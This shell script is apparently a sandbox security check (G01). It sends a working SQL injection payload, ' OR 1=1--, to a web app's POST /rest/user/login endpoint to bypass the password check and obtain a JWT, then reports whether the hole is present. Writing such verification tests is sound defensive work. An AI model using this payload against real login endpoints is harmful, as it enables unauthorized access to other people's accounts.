#!/bin/sh
# G01 — SQLi authentication bypass in POST /rest/user/login
# routes/login.ts:14 interpolates req.body.email into a raw SQL string. An email
# of  ' OR 1=1--  closes the literal and comments out the password check, so the
# query returns the first user and a JWT is issued without valid credentials.
set -u
BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"

# injection kept in a double-quoted shell var so the apostrophe stays literal;
# printf then builds valid JSON (no shell-quoting of the apostrophe needed).
inj="' OR 1=1--"
payload=$(printf '{"email":"%s","password":"not-the-password"}' "$inj")

resp=$(curl -s -w '\n%{http_code}' -X POST "$BASE/rest/user/login" \
  -H 'Content-Type: application/json' --data "$payload") || { echo "curl failed"; exit 2; }

body=$(printf '%s' "$resp" | sed '$d')
code=$(printf '%s' "$resp" | tail -n1)

echo "REQUEST : POST $BASE/rest/user/login"
echo "BODY    : $payload"
echo "HTTP    : $code"
echo "RESPONSE: $body"

token=$(printf '%s' "$body" | jq -r '.authentication.token // empty' 2>/dev/null)
umail=$(printf '%s' "$body" | jq -r '.authentication.umail // empty' 2>/dev/null)

if [ "$code" = "200" ] && [ -n "$token" ]; then
  echo "[VULN] authentication bypassed via SQL injection -> JWT issued for '$umail' with no valid credentials"
  exit 0
fi

echo "defense held (no token issued)"
exit 3
